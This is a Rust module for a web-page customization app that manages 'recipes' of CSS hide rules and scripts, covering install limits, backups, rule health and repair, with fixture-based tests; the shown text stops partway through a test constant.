pub mod bundled;
mod compile;
mod crowd;
#[cfg(test)]
mod fixture_audit;
mod health;
pub(crate) mod matcher;
mod performance;
mod prune;
pub(crate) mod route;
mod schema;
pub mod script_policy;
pub(crate) mod selector;
mod share;
pub(crate) mod usercss;
pub(crate) mod userscript;
#[cfg(test)]
mod userscript_tests {
    use super::userscript;

    #[test]
    fn rejects_remote_and_unsafe_grants() {
        for grant in [
            "GM_xmlhttpRequest",
            "GM.xmlHttpRequest",
            "GM_openInTab",
            "unsafeWindow",
        ] {
            let source = format!(
                "// ==UserScript==\n// @name Test\n// @match https://example.com/*\n// @grant none\n// ==/UserScript==\n{grant}"
            );
            assert!(userscript::convert(&source, |_| false).recipe.is_none());
        }
    }
}

pub use compile::{OptionChoices, page_script, page_script_with_local_settings};
pub(crate) use health::Probe as HealthProbe;
pub use health::Status as RuleHealthStatus;
pub(crate) use schema::is_script_text;
pub use schema::{
    DarkFixMethod, DarkFixMode, Hub, HubTab, MAX_HUB_LABEL_CHARS, MAX_HUB_TABS, MIN_HUB_TABS,
    MatchExpectation, Meta, OptionChoice, OptionGroup, OptionValue, Origin, Recipe, Rule, Selected,
    SiteOption, Target, TargetValue, VideoMenuKind, current_platform_tag,
};
pub(crate) use schema::{MENU_SELECTED_ATTRS, hides_content, validate_dark, validate_video_menu};
pub(crate) use selector::{
    CSS_PROPERTIES, DeclarationFault, SelectorFault, declaration_fault, is_selector_list,
    selector_fault, targets_page_root, validate_declarations, validate_selector,
};
pub(crate) use share::{MARKET_PREFIX, MAX_RECIPE_BYTES, MAX_SUMMARY_CHARS, is_plain_text};
pub use share::{RecipePreview, preview as preview_recipe};

use std::{
    collections::{BTreeMap, BTreeSet},
    fs,
    path::PathBuf,
    sync::{Mutex, PoisonError, RwLock},
};

use url::Url;

use crate::error::{Error, Result};
use crate::library::{LocalBlockLists, LocalMuteWordSettings, write_atomically};

const MAX_MADE_BYTES: usize = 256 * 1024;

fn now_secs() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |elapsed| elapsed.as_secs())
}

/// `1.2.3` as `1.2.4`; a version of any other shape is left as it is.
fn bumped_patch(version: &str) -> String {
    let parts: Vec<&str> = version.split('.').collect();
    match parts.as_slice() {
        [major, minor, patch] => patch
            .parse::<u32>()
            .ok()
            .and_then(|patch| patch.checked_add(1))
            .map_or_else(
                || version.to_owned(),
                |next| format!("{major}.{minor}.{next}"),
            ),
        _ => version.to_owned(),
    }
}

/// Ids of recipes the user or the assistant made. Every other recipe is added from the bundled
/// library (`bundled`).
const CUSTOM_PREFIX: &str = "custom.";

/// Recipes a free profile may have installed at once, counting library, assistant and own
/// recipes together. Pro is unlimited.
pub const FREE_RECIPES: usize = 3;

/// The recipes in effect: the ones the user or the assistant made (`custom.`) and the ones
/// installed from the library (`market.`, or `imported.` from earlier versions). Files live in
/// `dir`, the profile's recipe folder, so app updates never touch them; a switch of profile puts
/// another profile's folder in place (`adopt`). The page script is compiled on demand, because it
/// depends on the user's toggles.
pub struct Recipes {
    dir: RwLock<PathBuf>,
    custom: RwLock<BTreeMap<String, Recipe>>,
    imported: RwLock<BTreeMap<String, Recipe>>,
    health: RwLock<health::Store>,
    install: Mutex<()>,
}

impl Recipes {
    /// Loads every valid recipe in `dir`. A file that is unreadable or invalid is skipped, so a
    /// damaged file can never stop the app from starting. A fresh install has no recipes.
    pub fn load(dir: PathBuf) -> Result<Self> {
        let mut custom = BTreeMap::new();
        let mut imported = BTreeMap::new();
        for entry in fs::read_dir(&dir).into_iter().flatten().flatten() {
            let path = entry.path();
            if path.extension().is_none_or(|extension| extension != "json") {
                continue;
            }
            let Ok(text) = fs::read_to_string(&path) else {
                continue;
            };
            if let Ok(recipe) = parse_custom(&text) {
                custom.insert(recipe.id.clone(), recipe);
            } else if let Ok(recipe) = share::parse_shared(text.as_bytes(), share::Source::Stored) {
                imported.insert(recipe.id.clone(), recipe);
            }
        }
        Ok(Self {
            health: RwLock::new(health::Store::load(dir.join(health::FILE_NAME))),
            dir: RwLock::new(dir),
            custom: RwLock::new(custom),
            imported: RwLock::new(imported),
            install: Mutex::new(()),
        })
    }

    /// Takes over `other`'s folder and recipes, as a switch of profile does.
    pub fn adopt(&self, other: Recipes) {
        let Recipes {
            dir,
            custom,
            imported,
            health,
            install: _,
        } = other;
        *self.dir.write().unwrap_or_else(PoisonError::into_inner) =
            dir.into_inner().unwrap_or_else(PoisonError::into_inner);
        *self.custom.write().unwrap_or_else(PoisonError::into_inner) =
            custom.into_inner().unwrap_or_else(PoisonError::into_inner);
        *self
            .imported
            .write()
            .unwrap_or_else(PoisonError::into_inner) = imported
            .into_inner()
            .unwrap_or_else(PoisonError::into_inner);
        *self.health.write().unwrap_or_else(PoisonError::into_inner) =
            health.into_inner().unwrap_or_else(PoisonError::into_inner);
    }

    /// The rules of the recipe that were counted without a match, for Settings.
    pub fn health_status(&self, recipe_id: &str) -> Vec<RuleHealthStatus> {
        let Some(recipe) = self.get(recipe_id) else {
            return Vec::new();
        };
        self.health().statuses(&recipe)
    }

    /// The ids of the recipe's rules whose last repair can still be undone.
    pub fn repaired_rules(&self, recipe_id: &str) -> Vec<String> {
        self.health().repaired(recipe_id)
    }

    fn health(&self) -> std::sync::RwLockReadGuard<'_, health::Store> {
        self.health.read().unwrap_or_else(PoisonError::into_inner)
    }

    fn health_mut(&self) -> std::sync::RwLockWriteGuard<'_, health::Store> {
        self.health.write().unwrap_or_else(PoisonError::into_inner)
    }

    fn known_rule(&self, recipe_id: &str, rule_id: &str) -> Result<Recipe> {
        let recipe = self.get(recipe_id).ok_or(Error::UnknownSite)?;
        if recipe.rules.iter().any(|rule| rule.id() == rule_id) {
            Ok(recipe)
        } else {
            Err(Error::UnknownSite)
        }
    }

    /// Stops a rule from running without editing its recipe; `enable_rule` puts it back.
    pub fn disable_rule(&self, recipe_id: &str, rule_id: &str) -> Result<()> {
        self.known_rule(recipe_id, rule_id)?;
        self.health_mut().disable(recipe_id, rule_id)
    }

    pub fn enable_rule(&self, recipe_id: &str, rule_id: &str) -> Result<()> {
        self.known_rule(recipe_id, rule_id)?;
        self.health_mut().enable(recipe_id, rule_id)
    }

    /// Hides the stale warning for one rule and scope until a page shows a match for it again.
    pub fn dismiss_rule_health(
        &self,
        recipe_id: &str,
        rule_id: &str,
        scope_index: usize,
    ) -> Result<()> {
        let recipe = self.known_rule(recipe_id, rule_id)?;
        if scope_index >= recipe.matches.len() {
            return Err(Error::UnknownSite);
        }
        self.health_mut().dismiss(recipe_id, rule_id, scope_index)
    }

    /// Whether the page is one the rule is written for: inside a `match` pattern of the recipe
    /// and of the rule's own `on`.
    pub fn rule_covers(&self, recipe_id: &str, rule_id: &str, url: &Url) -> bool {
        self.get(recipe_id)
            .and_then(|recipe| {
                let rule = recipe.rules.iter().find(|rule| rule.id() == rule_id)?;
                Some(!health::eligible_scopes(&recipe, rule, url).is_empty())
            })
            .unwrap_or(false)
    }

    /// The selectors worth counting on this page, with the recipe scopes it is eligible in.
    pub(crate) fn health_probes(&self, url: &Url, choices: &OptionChoices) -> Vec<HealthProbe> {
        health::probes(&self.covering(url), url, choices, &self.health())
    }

    /// Records one page load: `counts[i]` is what `probes[i]` matched. Probes from an earlier
    /// recipe version or a rule that is gone are dropped, so a slow page cannot revive them.
    pub(crate) fn record_health(&self, probes: &[HealthProbe], counts: &[i64]) -> Result<()> {
        let current: Vec<usize> = probes
            .iter()
            .enumerate()
            .filter(|(_, probe)| {
                self.get(&probe.recipe_id).is_some_and(|recipe| {
                    recipe.version == probe.recipe_version
                        && recipe.rules.iter().any(|rule| rule.id() == probe.rule_id)
                })
            })
            .map(|(index, _)| index)
            .collect();
        let probes: Vec<HealthProbe> = current.iter().map(|&i| probes[i].clone()).collect();
        let counts: Vec<i64> = current.iter().map(|&i| counts[i]).collect();
        self.health_mut().observe(&probes, &counts, now_secs())
    }

    /// Replaces one rule of a recipe the user made with `rule` (same id) when it is still
    /// `expected`, keeping the old rule so the change can be undone, and bumps the recipe's patch
    /// version. Installed recipes are never edited.
    pub fn replace_rule(&self, recipe_id: &str, expected: &Rule, rule: Rule) -> Result<Recipe> {
        let mut recipe = self.known_rule(recipe_id, rule.id())?;
        if !recipe_id.starts_with(CUSTOM_PREFIX) {
            return Err(Error::Recipe(
                "only a recipe you made can be repaired; disable the rule instead".into(),
            ));
        }
        let index = recipe
            .rules
            .iter()
            .position(|existing| existing.id() == rule.id())
            .ok_or(Error::UnknownSite)?;
        if recipe.rules[index] != *expected {
            return Err(Error::Recipe(
                "the rule changed since the repair was proposed; ask again".into(),
            ));
        }
        let original = recipe.clone();
        let previous = std::mem::replace(&mut recipe.rules[index], rule);
        recipe.version = bumped_patch(&recipe.version);
        let saved = self.save_made(&recipe)?;
        if let Err(error) = self.health_mut().replaced(recipe_id, previous) {
            return match self.save_made(&original) {
                Ok(_) => Err(error),
                Err(rollback) => Err(Error::Recipe(format!(
                    "{error}; restoring the original recipe also failed: {rollback}"
                ))),
            };
        }
        Ok(saved)
    }

    /// Replaces the rule with the same id in a recipe the user made, and bumps the recipe's patch
    /// version. Installed recipes are never edited.
    pub fn update_made_rule(&self, recipe_id: &str, rule: Rule) -> Result<Recipe> {
        if !recipe_id.starts_with(CUSTOM_PREFIX) {
            return Err(Error::UnknownSite);
        }
        let mut recipe = self.get(recipe_id).ok_or(Error::UnknownSite)?;
        let index = recipe
            .rules
            .iter()
            .position(|existing| existing.id() == rule.id())
            .ok_or(Error::UnknownSite)?;
        recipe.rules[index] = rule;
        recipe.version = bumped_patch(&recipe.version);
        self.save_made(&recipe)
    }

    /// Puts back the rule the last repair replaced.
    pub fn undo_rule_repair(&self, recipe_id: &str, rule_id: &str) -> Result<Recipe> {
        let mut recipe = self.known_rule(recipe_id, rule_id)?;
        let previous = self
            .health()
            .previous(recipe_id, rule_id)
            .ok_or(Error::UnknownSite)?;
        let index = recipe
            .rules
            .iter()
            .position(|existing| existing.id() == rule_id)
            .ok_or(Error::UnknownSite)?;
        let repaired = recipe.rules[index].clone();
        let original_version = recipe.version.clone();
        recipe.rules[index] = previous;
        recipe.version = bumped_patch(&recipe.version);
        let saved = self.save_made(&recipe)?;
        if let Err(error) = self.health_mut().undone(recipe_id, rule_id) {
            let mut rollback = saved.clone();
            rollback.rules[index] = repaired;
            rollback.version = original_version;
            return match self.save_made(&rollback) {
                Ok(_) => Err(error),
                Err(rollback_error) => Err(Error::Recipe(format!(
                    "{error}; restoring the repaired recipe also failed: {rollback_error}"
                ))),
            };
        }
        Ok(saved)
    }

    /// Where the recipe `id` is saved.
    fn file(&self, id: &str) -> PathBuf {
        self.dir
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .join(format!("{id}.json"))
    }

    /// Made recipes first, then installed ones, each in id order.
    pub fn all(&self) -> Vec<Recipe> {
        let custom = self.custom.read().unwrap_or_else(PoisonError::into_inner);
        let imported = self.imported.read().unwrap_or_else(PoisonError::into_inner);
        custom.values().chain(imported.values()).cloned().collect()
    }

    pub fn get(&self, id: &str) -> Option<Recipe> {
        self.all().into_iter().find(|recipe| recipe.id == id)
    }

    /// The first recipe whose `match` patterns cover this page: a made one before an installed one.
    pub fn for_url(&self, url: &Url) -> Option<Recipe> {
        self.all().into_iter().find(|recipe| recipe.covers(url))
    }

    /// The name to show for a site the user has no recipe for: the installed recipe that covers
    /// it, else the bundled official one, so Usage names Reddit the same whether or not its
    /// recipe was added.
    pub fn site_name(&self, url: &Url) -> Option<String> {
        self.for_url(url).map(|recipe| recipe.name).or_else(|| {
            bundled::all()
                .iter()
                .filter(|bundled| bundled.is_official() && bundled.recipe.covers(url))
                .map(|bundled| bundled.recipe.name.clone())
                .next()
        })
    }

    /// Every recipe that covers this page. A made recipe and an installed one can both cover a
    /// site; both apply.
    pub fn covering(&self, url: &Url) -> Vec<Recipe> {
        self.all()
            .into_iter()
            .filter(|recipe| recipe.covers(url))
            .collect()
    }

    /// The address to open in place of `url`, when a recipe covering it has measured a faster way
    /// to the same page (`performance.entry`).
    pub fn entry_for(&self, url: &Url) -> Option<Url> {
        self.covering(url).iter().find_map(|recipe| {
            recipe
                .performance
                .as_ref()?
                .entry_for(url, current_platform_tag())
        })
    }

    /// Whether a recipe covering `url` asks for the ad blocker's element-hiding rules to be left
    /// off (`performance.adBlock`).
    pub fn skips_element_hiding(&self, url: &Url) -> bool {
        self.covering(url).iter().any(|recipe| {
            recipe
                .performance
                .as_ref()
                .is_some_and(|performance| performance.skips_element_hiding())
        })
    }

    /// The script injected into every site view: all recipes, matched by the page itself.
    pub fn script(&self, choices: &OptionChoices) -> Result<String> {
        let mut recipes = self.all();
        let health = self.health();
        for recipe in &mut recipes {
            recipe
                .rules
                .retain(|rule| !health.is_disabled(&recipe.id, rule.id()));
        }
        drop(health);
        page_script(&recipes, choices)
    }

    pub fn script_with_local_settings(
        &self,
        choices: &OptionChoices,
        mute_words: &LocalMuteWordSettings,
        block_lists: &LocalBlockLists,
    ) -> Result<String> {
        let mut recipes = self.all();
        let health = self.health();
        for recipe in &mut recipes {
            recipe
                .rules
                .retain(|rule| !health.is_disabled(&recipe.id, rule.id()));
        }
        drop(health);
        page_script_with_local_settings(&recipes, choices, mute_words, block_lists)
    }

    /// Saves a recipe the assistant made: a `custom.` recipe. It is validated again here,
    /// whatever produced it.
    pub fn save_made(&self, recipe: &Recipe) -> Result<Recipe> {
        let saved = parse_custom(&serde_json::to_string(recipe)?)?;
        write_atomically(&self.file(&saved.id), &serde_json::to_vec_pretty(&saved)?)?;
        self.custom
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .insert(saved.id.clone(), saved.clone());
        Ok(saved)
    }

    /// Deletes a `custom.` recipe the user made, as the picker's undo does when its rule was the
    /// recipe's first.
    pub fn remove_made(&self, id: &str) -> Result<()> {
        if !id.starts_with(CUSTOM_PREFIX) {
            return Err(Error::UnknownSite);
        }
        match fs::remove_file(self.file(id)) {
            Err(error) if error.kind() != std::io::ErrorKind::NotFound => return Err(error.into()),
            _ => {}
        }
        self.custom
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .remove(id);
        Ok(())
    }

    /// Deletes an installed recipe, a library one or one an earlier version imported from text; its saved switches are left behind and are harmless.
    pub fn remove_imported(&self, id: &str) -> Result<()> {
        if self.imported_version(id).is_none() {
            return Err(Error::UnknownSite);
        }
        match fs::remove_file(self.file(id)) {
            Err(error) if error.kind() != std::io::ErrorKind::NotFound => return Err(error.into()),
            _ => {}
        }
        self.imported
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .remove(id);
        self.health_mut().forget_recipe(id)
    }

    /// Saves a recipe of the bundled library. It was parsed as a bundled recipe when the app
    /// started; this only refuses anything that is not a `market.` recipe labelled imported.
    pub fn save_bundled(&self, recipe: Recipe) -> Result<Recipe> {
        if !recipe.id.starts_with(share::MARKET_PREFIX) || recipe.origin != Origin::Imported {
            return Err(Error::UnknownSite);
        }
        self.store_imported(recipe)
    }

    /// Installs a recipe the profile does not have yet; a free profile is refused past
    /// `FREE_RECIPES`. The check and the save hold one gate, so concurrent installs cannot pass it.
    pub fn install_made(&self, recipe: &Recipe, pro: bool) -> Result<Recipe> {
        let _gate = self.install.lock().unwrap_or_else(PoisonError::into_inner);
        self.check_installs(&[recipe.id.as_str()], pro)?;
        self.save_made(recipe)
    }

    pub fn install_bundled(&self, recipe: Recipe, pro: bool) -> Result<Recipe> {
        let _gate = self.install.lock().unwrap_or_else(PoisonError::into_inner);
        self.check_installs(&[recipe.id.as_str()], pro)?;
        self.save_bundled(recipe)
    }

    /// Restores the recipes of a backup. The cap is checked for the whole set before any is written.
    pub fn install_backup(&self, recipes: &[Recipe], pro: bool) -> Result<()> {
        let _gate = self.install.lock().unwrap_or_else(PoisonError::into_inner);
        let ids: Vec<&str> = recipes.iter().map(|recipe| recipe.id.as_str()).collect();
        self.check_installs(&ids, pro)?;
        for recipe in recipes {
            self.save_backup(recipe)?;
        }
        Ok(())
    }

    /// The free plan's recipe limit when it stops `id` from being installed.
    pub fn limit_reached(&self, id: &str, pro: bool) -> Option<usize> {
        self.check_installs(&[id], pro).err().map(|_| FREE_RECIPES)
    }

    fn check_installs(&self, ids: &[&str], pro: bool) -> Result<()> {
        if pro {
            return Ok(());
        }
        let custom = self.custom.read().unwrap_or_else(PoisonError::into_inner);
        let imported = self.imported.read().unwrap_or_else(PoisonError::into_inner);
        let new: BTreeSet<&str> = ids
            .iter()
            .copied()
            .filter(|id| !custom.contains_key(*id) && !imported.contains_key(*id))
            .collect();
        if custom.len() + imported.len() + new.len() <= FREE_RECIPES {
            Ok(())
        } else {
            Err(Error::ProRequired)
        }
    }

    pub fn imported_version(&self, id: &str) -> Option<String> {
        self.imported
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .get(id)
            .map(|recipe| recipe.version.clone())
    }

    fn store_imported(&self, recipe: Recipe) -> Result<Recipe> {
        write_atomically(&self.file(&recipe.id), &serde_json::to_vec_pretty(&recipe)?)?;
        self.imported
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .insert(recipe.id.clone(), recipe.clone());
        Ok(recipe)
    }

    pub fn save_backup(&self, recipe: &Recipe) -> Result<Recipe> {
        let parsed = parse_backup(&serde_json::to_string(recipe)?)?;
        if parsed.id.starts_with(CUSTOM_PREFIX) {
            self.save_made(&parsed)
        } else if parsed.id.starts_with(share::MARKET_PREFIX) {
            self.store_imported(parsed)
        } else {
            Err(Error::UnknownSite)
        }
    }

    /// Puts back a recipe this profile already held, exactly as it was. It passed its own checks
    /// when it was saved or loaded, and a rollback must not lose it to the stricter rules for files
    /// that come from outside.
    pub fn restore_original(&self, recipe: &Recipe) -> Result<Recipe> {
        if recipe.id.starts_with(CUSTOM_PREFIX) {
            self.save_made(recipe)
        } else if recipe.id.starts_with(share::MARKET_PREFIX) {
            self.store_imported(recipe.clone())
        } else {
            Err(Error::UnknownSite)
        }
    }

    pub fn remove_backup(&self, id: &str) -> Result<()> {
        let custom = self
            .custom
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .contains_key(id);
        let imported = self
            .imported
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .contains_key(id);
        if !custom && !imported {
            return Err(Error::UnknownSite);
        }
        match fs::remove_file(self.file(id)) {
            Err(error) if error.kind() != std::io::ErrorKind::NotFound => return Err(error.into()),
            _ => {}
        }
        self.custom
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .remove(id);
        self.imported
            .write()
            .unwrap_or_else(PoisonError::into_inner)
            .remove(id);
        Ok(())
    }
}

/// A recipe as the bundled library and the share check read it: its own claims about origin are
/// ignored, its id must be a `market.` one, and its scripts must pass the policy.
pub fn parse_bundled_recipe(bytes: &[u8]) -> Result<Recipe> {
    share::parse_shared(bytes, share::Source::Bundled)
}

/// Validates a recipe that comes out of a backup archive.
///
/// An archive proves nothing about who wrote it: the `origin` it claims and a `market.official.`
/// id are only text. A `custom.*` recipe is held to the rules of an imported one (script policy,
/// no `videoMenu`, no crowd rules). A `market.official.*` recipe is replaced by the copy bundled
/// in this app; one with no bundled copy must also pass the rules for imported recipes. Installed
/// copies already on the device are loaded as before, so an older copy of an official recipe keeps
/// its tier after an app update.
pub fn parse_backup(text: &str) -> Result<Recipe> {
    if let Ok(recipe) = parse_custom(text) {
        recipe.validate_untrusted_copy()?;
        return Ok(recipe);
    }
    let recipe = share::parse_shared(text.as_bytes(), share::Source::Stored)?;
    if !recipe.id.starts_with(bundled::OFFICIAL_ID_PREFIX) {
        return Ok(recipe);
    }
    match bundled::find(&recipe.id) {
        Some(bundled) => Ok(bundled.recipe.clone()),
        None => {
            recipe.validate_untrusted_copy()?;
            Ok(recipe)
        }
    }
}

fn parse_custom(text: &str) -> Result<Recipe> {
    if text.len() > MAX_MADE_BYTES {
        return Err(Error::Recipe("the recipe is too large".into()));
    }
    let recipe = Recipe::parse(text)?;
    let id_is_safe = recipe.id.len() <= 80
        && recipe.id.strip_prefix(CUSTOM_PREFIX).is_some_and(|rest| {
            !rest.is_empty()
                && rest
                    .chars()
                    .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '.' || c == '-')
        });
    if id_is_safe && matches!(recipe.origin, Origin::User | Origin::Ai) {
        Ok(recipe)
    } else {
        Err(Error::UnknownSite)
    }
}

/// Test-only: the official recipes, as the app bundles them.
#[cfg(test)]
pub(crate) fn official_recipes() -> Vec<Recipe> {
    bundled::all()
        .iter()
        .filter(|bundled| bundled.is_official())
        .map(|bundled| bundled.recipe.clone())
        .collect()
}

/// Test-only: every official recipe installed, as if the user had installed them all.
#[cfg(test)]
impl Recipes {
    pub fn official_installed() -> Self {
        let imported = official_recipes()
            .into_iter()
            .map(|recipe| (recipe.id.clone(), recipe))
            .collect();
        Self {
            dir: RwLock::new(PathBuf::from("/nonexistent/openmedia-test")),
            custom: RwLock::new(BTreeMap::new()),
            imported: RwLock::new(imported),
            health: RwLock::new(health::Store::default()),
            install: Mutex::new(()),
        }
    }
}

#[cfg(test)]
mod tests {
    use std::{fs, path::Path};

    use scraper::{Html, Selector};

    use super::compile::recipe_css;
    use super::schema::Rule;
    use super::*;

    const OFFICIAL_PREFIX: &str = "market.official.";

    fn site_of(recipe: &Recipe) -> &str {
        recipe.id.strip_prefix(OFFICIAL_PREFIX).unwrap()
    }

    fn fixture_names(site: &str) -> Vec<String> {
        let fixtures_root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/fixtures");
        fs::read_dir(fixtures_root.join(site))
            .unwrap_or_else(|_| panic!("site {site} has no fixtures"))
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect()
    }

    #[test]
    fn a_site_without_an_installed_recipe_is_named_by_its_official_one() {
        let none = Recipes {
            dir: RwLock::new(PathBuf::from("/nonexistent/openmedia-test")),
            custom: RwLock::new(BTreeMap::new()),
            imported: RwLock::new(BTreeMap::new()),
            health: RwLock::new(health::Store::default()),
            install: Mutex::new(()),
        };
        let name = |host: &str| none.site_name(&Url::parse(&format!("https://{host}/")).unwrap());
        assert_eq!(name("reddit.com").as_deref(), Some("Reddit"));
        assert_eq!(name("www.instagram.com").as_deref(), Some("Instagram"));
        assert_eq!(name("example.org"), None);
    }

    #[test]
    fn every_official_recipe_parses_validates_and_is_named_for_its_site() {
        let recipes = official_recipes();
        assert!(!recipes.is_empty());
        let mut ids: Vec<_> = recipes.iter().map(|r| r.id.as_str()).collect();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), recipes.len());
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/official");
        for recipe in &recipes {
            assert!(recipe.id.starts_with(OFFICIAL_PREFIX), "{}", recipe.id);
            assert!(dir.join(format!("{}.json", site_of(recipe))).exists());
            assert!(recipe.homepage().is_some(), "{} has no homepage", recipe.id);
        }
    }

    #[test]
    fn official_files_carry_a_name_the_worker_accepts_as_origin() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/official");
        for entry in fs::read_dir(dir).unwrap() {
            let text = fs::read_to_string(entry.unwrap().path()).unwrap();
            let value: serde_json::Value = serde_json::from_str(&text).unwrap();
            assert_eq!(value["origin"], "user");
        }
    }

    #[test]
    fn official_platform_tags_follow_the_fixtures() {
        for recipe in official_recipes() {
            // A hub that only opens pages has no rules, so there is no page to fixture.
            if recipe.rules.is_empty() {
                continue;
            }
            let names = fixture_names(site_of(&recipe));
            let mut expected = Vec::new();
            if names.iter().any(|name| name.starts_with("desktop-")) {
                expected.push("desktop");
            }
            if names.iter().any(|name| !name.starts_with("desktop-")) {
                expected.push("mobile");
            }
            let mut tags: Vec<&str> = recipe.tags.iter().map(String::as_str).collect();
            tags.sort_unstable();
            assert_eq!(tags, expected, "{}", recipe.id);
        }
    }

    fn fixture_pages(recipe: &Recipe) -> Vec<Html> {
        let fixtures_root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/fixtures");
        let pages: Vec<Html> = fs::read_dir(fixtures_root.join(site_of(recipe)))
            .unwrap_or_else(|_| panic!("recipe {} has no fixtures", recipe.id))
            .map(|entry| Html::parse_document(&fs::read_to_string(entry.unwrap().path()).unwrap()))
            .collect();
        assert!(!pages.is_empty(), "recipe {} has no fixtures", recipe.id);
        pages
    }

    #[test]
    fn no_hide_rule_touches_an_element_a_fixture_marks_data_keep_or_its_ancestors() {
        let keep = Selector::parse("[data-keep]").unwrap();
        for recipe in official_recipes() {
            if recipe.rules.is_empty() {
                continue;
            }
            for page in fixture_pages(&recipe) {
                let mut hidden = std::collections::HashSet::new();
                for rule in &recipe.rules {
                    if let Rule::Hide { target, .. } = rule {
                        let selector = Selector::parse(&target.css).unwrap();
                        hidden.extend(
                            page.select(&selector)
                                .map(|element| (rule.id(), element.id())),
                        );
                    }
                }
                for element in page.select(&keep) {
                    for node in
                        std::iter::once(element.id()).chain(element.ancestors().map(|n| n.id()))
                    {
                        let culprit = hidden.iter().find(|(_, id)| *id == node);
                        assert!(
                            culprit.is_none(),
                            "{}: rule {:?} hides a protected element or its ancestor",
                            recipe.id,
                            culprit.map(|(rule, _)| rule)
                        );
                    }
                }
            }
        }
    }

    #[test]
    fn every_official_rule_matches_something_in_its_dom_fixtures() {
        let mut unmatched = Vec::new();
        for recipe in official_recipes() {
            if recipe.rules.is_empty() {
                continue;
            }
            let pages = fixture_pages(&recipe);
            for rule in &recipe.rules {
                let (Rule::Hide { target, .. } | Rule::Css { target, .. }) = rule else {
                    continue;
                };
                let selector = Selector::parse(&target.css).unwrap();
                let matched = pages
                    .iter()
                    .any(|page| page.select(&selector).next().is_some());
                if !matched {
                    unmatched.push(format!("{}: {}", recipe.id, rule.id()));
                }
            }
        }
        assert!(
            unmatched.is_empty(),
            "rules that match nothing in their fixtures:\n{}",
            unmatched.join("\n")
        );
    }

    #[test]
    fn selector_eval_fixtures_check_positive_negative_and_dom_variants() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/fixtures/selector-eval");
        let stable = Selector::parse("[data-testid=\"recommended-card\"]").unwrap();
        let unrelated = Selector::parse("[data-testid=\"news-card\"]").unwrap();
        for (file, expected_stable, expected_unrelated) in [
            ("baseline.html", 1, 0),
            ("redesigned.html", 1, 0),
            ("unrelated.html", 0, 1),
        ] {
            let html = fs::read_to_string(root.join(file)).unwrap();
            let page = Html::parse_document(&html);
            assert_eq!(
                page.select(&stable).count(),
                expected_stable,
                "{file}: stable selector"
            );
            assert_eq!(
                page.select(&unrelated).count(),
                expected_unrelated,
                "{file}: negative control"
            );
        }
    }

    const TOGGLED: &str = r#"{"schema":1,"id":"t.default","name":"T","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://t.example/*"],
      "options":[
        {"id":"nag","label":"Nag","description":"d","group":"annoyance","default":true},
        {"id":"feed","label":"Feed","description":"d","group":"content","default":false}],
      "rules":[
        {"id":"r1","label":"l","type":"hide","option":"nag","target":{"css":".nag"}},
        {"id":"r2","label":"l","type":"hide","option":"feed","target":{"css":".feed"}},
        {"id":"r3","label":"l","type":"css","option":"nag","target":{"css":"body"},"declarations":{"overflow-y":"auto"}},
        {"id":"r4","label":"l","type":"hide","target":{"css":".always"}}]}"#;

    fn css_for(choices: &[(&str, bool)]) -> String {
        let recipe = Recipe::parse(TOGGLED).unwrap();
        let saved = choices
            .iter()
            .map(|(option, on)| ((*option).to_owned(), OptionValue::Toggle(*on)))
            .collect();
        recipe_css(
            &recipe,
            &OptionChoices::from([("t.default".to_owned(), saved)]),
        )
    }

    #[test]
    fn options_start_at_their_defaults_and_rules_without_one_always_apply() {
        let css = css_for(&[]);
        assert!(css.contains(".nag{display:none!important}"));
        assert!(css.contains("body{overflow-y:auto!important;}"));
        assert!(css.contains(".always{display:none!important}"));
        assert!(!css.contains(".feed"));
    }

    #[test]
    fn match_expectation_is_opt_in_and_limited_to_selector_rules() {
        let expected = Recipe::parse(
            r#"{"schema":1,"id":"custom.test","name":"Test","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://example.com/*"],"rules":[{"id":"r","label":"Rule","type":"hide","expect":"match","target":{"css":".item"}}]}"#,
        )
        .unwrap();
        assert!(expected.rules[0].expects_match());
        assert_eq!(expected.rules[0].health_selector(), Some(".item"));

        let unsupported = r#"{"schema":1,"id":"custom.test","name":"Test","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://example.com/*"],"rules":[{"id":"r","label":"Rule","type":"hide","expect":"never","target":{"css":".item"}}]}"#;
        assert!(Recipe::parse(unsupported).is_err());
        let script = r#"{"schema":1,"id":"custom.test","name":"Test","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://example.com/*"],"rules":[{"id":"r","label":"Rule","type":"script","expect":"match","code":"document.title"}]}"#;
        assert!(Recipe::parse(script).is_err());
    }

    #[test]
    fn schema_one_recipes_load_as_the_current_schema_and_are_saved_that_way() {
        let old = r#"{"schema":1,"id":"custom.old","name":"Old","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://example.com/*"],"rules":[{"id":"r","label":"Rule","type":"hide","target":{"css":".item"}}]}"#;
        let recipe = Recipe::parse(old).unwrap();
        assert_eq!(recipe.schema, 4);
        assert!(!recipe.rules[0].expects_match());
        assert!(
            serde_json::to_string(&recipe)
                .unwrap()
                .contains(r#""schema":4"#)
        );
        assert!(Recipe::parse(&old.replace(r#""schema":1"#, r#""schema":5"#)).is_err());
    }

    const REPAIRABLE: &str = r#"{"schema":2,"id":"custom.test","name":"Test","version":"1.0.9","origin":"ai","tags":["desktop","mobile"],"match":["https://example.com/*"],
        "options":[{"id":"nag","label":"Nag","description":"A nag","group":"annoyance","default":true}],
